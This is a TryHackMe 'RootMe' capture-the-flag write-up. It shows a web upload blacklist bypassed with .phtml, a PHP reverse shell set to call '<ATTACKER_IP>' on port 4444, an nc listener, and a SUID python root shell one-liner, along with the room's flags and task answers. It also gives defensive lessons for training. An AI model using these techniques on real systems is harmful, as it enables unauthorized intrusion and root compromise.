---
tags:
  - CTF
  - TryHackMe
  - writeup
  - web
  - file-upload
  - extension-bypass
  - php
  - suid
  - python
  - gtfobins
  - linux-privesc
  - beginner
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  user: "THM{y0u_g0t_a_sh3ll}"
  root: "THM{pr1v1l3g3_3sc4l4t10n}"
---

# RootMe — TryHackMe

---

## Summary

Guided beginner room covering web enumeration, file upload exploitation, and SUID privilege escalation. Apache on port 80 hosts a site with a hidden `/panel/` directory (discovered via gobuster) containing a file upload form. The `.php` extension is blacklisted, but alternatives like `.php5` or `.phtml` bypass the filter. Uploading a PHP reverse shell and triggering it via `/uploads/` gives a www-data shell. Privilege escalation uses a SUID bit on `/usr/bin/python`, exploited via GTFOBins to spawn a root shell.

---

## Flags

| Question | Answer |
|----------|--------|
| user.txt | `THM{y0u_g0t_a_sh3ll}` |
| root.txt | `THM{pr1v1l3g3_3sc4l4t10n}` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
```

Two ports open. Apache 2.4.41 on port 80, SSH on port 22.

### Directory Enumeration

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

```
/panel/    (Status: 301) — file upload form
/uploads/  (Status: 301) — uploaded file storage
```

**Hidden directory:** `/panel/`

---

## Step 1 — File Upload with Extension Bypass (User Flag)

### The Upload Form

`http://<TARGET_IP>/panel/` presents a file upload form. Uploading a standard `.php` file returns an error: PHP extensions are not allowed.

### Bypassing the Extension Filter

The filter only blocks `.php`. Alternative PHP extensions that Apache processes:

- `.php5`
- `.phtml`
- `.php3`, `.php4`
- `.phps`

Prepare a PHP reverse shell (Pentest Monkey's `php-reverse-shell.php`), update the IP and port, then rename:

```bash
cp php-reverse-shell.php shell.phtml
# Edit shell.phtml: set $ip = '<ATTACKER_IP>' and $port = 4444
```

Upload `shell.phtml` via `/panel/`. The upload succeeds.

### Triggering the Shell

Start a listener:

```bash
nc -lnvp 4444
```

Navigate to the uploaded file:

```
http://<TARGET_IP>/uploads/shell.phtml
```

```
www-data@rootme:~$ id
uid=33(www-data) gid=33(www-data)
```

> [!tip] **PHP Extension Alternatives**
> When `.php` is blocked, try `.phtml`, `.php5`, `.php3`, `.php4`, `.phps`, `.php7`, or `.phar`. Apache's default config often processes multiple PHP extensions. Check `/etc/apache2/mods-enabled/php*.conf` to see which extensions are registered.

### User Flag

```bash
find / -name "user.txt" 2>/dev/null
cat /var/www/user.txt
# THM{y0u_g0t_a_sh3ll}
```

---

## Step 2 — SUID Python Privilege Escalation (Root Flag)

### Finding SUID Binaries

```bash
find / -perm -u=s -type f 2>/dev/null
```

Among the results, one stands out as unusual:

```
/usr/bin/python
```

Python with the SUID bit set is a direct root vector.

### GTFOBins Exploitation

```bash
/usr/bin/python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

```
# id
uid=33(www-data) gid=33(www-data) euid=0(root)
# whoami
root
```

The `-p` flag preserves the effective UID (root) from the SUID binary.

### Root Flag

```bash
cat /root/root.txt
# THM{pr1v1l3g3_3sc4l4t10n}
```

---

## Attack Chain Summary

```
Port 80 Apache → gobuster → /panel/ (file upload)
  → .php blocked → rename to .phtml (extension bypass)
  → Upload PHP reverse shell → trigger via /uploads/shell.phtml
  → www-data shell → user.txt
  → find SUID binaries → /usr/bin/python (SUID root)
  → python os.execl("/bin/sh", "sh", "-p") → root
  → root.txt
```

---

## Key Concepts

**File Upload Extension Bypass**

Web applications often use blacklists to block dangerous file extensions like `.php`. This fails because Apache can be configured to process multiple extensions as PHP (`.phtml`, `.php5`, `.php3`, etc.). The secure approach is an allowlist that only permits known-safe extensions (`.jpg`, `.png`, `.pdf`) combined with server-side MIME type validation and storing uploads outside the web root. Content-type headers can also be spoofed, so they should never be the sole validation mechanism.

**SUID Python = Instant Root**

When Python has the SUID bit set, it runs with the file owner's privileges (root). Python's `os` module provides direct access to system calls: `os.execl()` replaces the current process with a new one (a shell), `os.system()` executes a command in a subshell, and `os.setuid(0)` explicitly sets the UID to root. Any interpreted language (Python, Perl, Ruby) with SUID is a trivial privesc vector because the interpreter can execute arbitrary code.

**Uploads Directory as Execution Path**

The uploaded shell is stored in `/uploads/` and is directly accessible via HTTP. This means Apache serves and executes the PHP file when requested. In secure configurations, upload directories should have execution disabled (`php_flag engine off` in `.htaccess`), files should be renamed to random strings, and uploads should be stored outside the document root.

---

## Task Answers

| Question | Answer |
|----------|--------|
| How many ports are open? | `2` |
| What version of Apache? | `2.4.41` |
| What service on port 22? | `ssh` |
| Hidden directory? | `/panel/` |
| user.txt | `THM{y0u_g0t_a_sh3ll}` |
| Weird SUID file? | `/usr/bin/python` |
| root.txt | `THM{pr1v1l3g3_3sc4l4t10n}` |

---

## Lessons Learned

1. **Extension blacklists are trivially bypassable.** Blocking `.php` while allowing `.phtml` and `.php5` is security theater. Always use extension allowlists on upload forms and disable PHP execution in upload directories.

2. **SUID on interpreters (Python, Perl, Ruby) is always exploitable.** Any SUID interpreted language binary lets you execute arbitrary code as root. There is no safe way to have SUID on an interpreter. Flag these as critical in any assessment.

3. **Uploaded files in web-accessible directories enable code execution.** If the upload directory is within the document root and PHP execution is enabled, any uploaded PHP file becomes a webshell. Store uploads outside the web root or in a directory with execution disabled.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory enumeration (found /panel/, /uploads/) |
| PHP reverse shell (Pentest Monkey) | Initial foothold via file upload |
| `nc` | Reverse shell listener |
| `find` | SUID binary discovery |
| GTFOBins | Python SUID exploitation reference |

---

*TryHackMe — RootMe | Pwned*
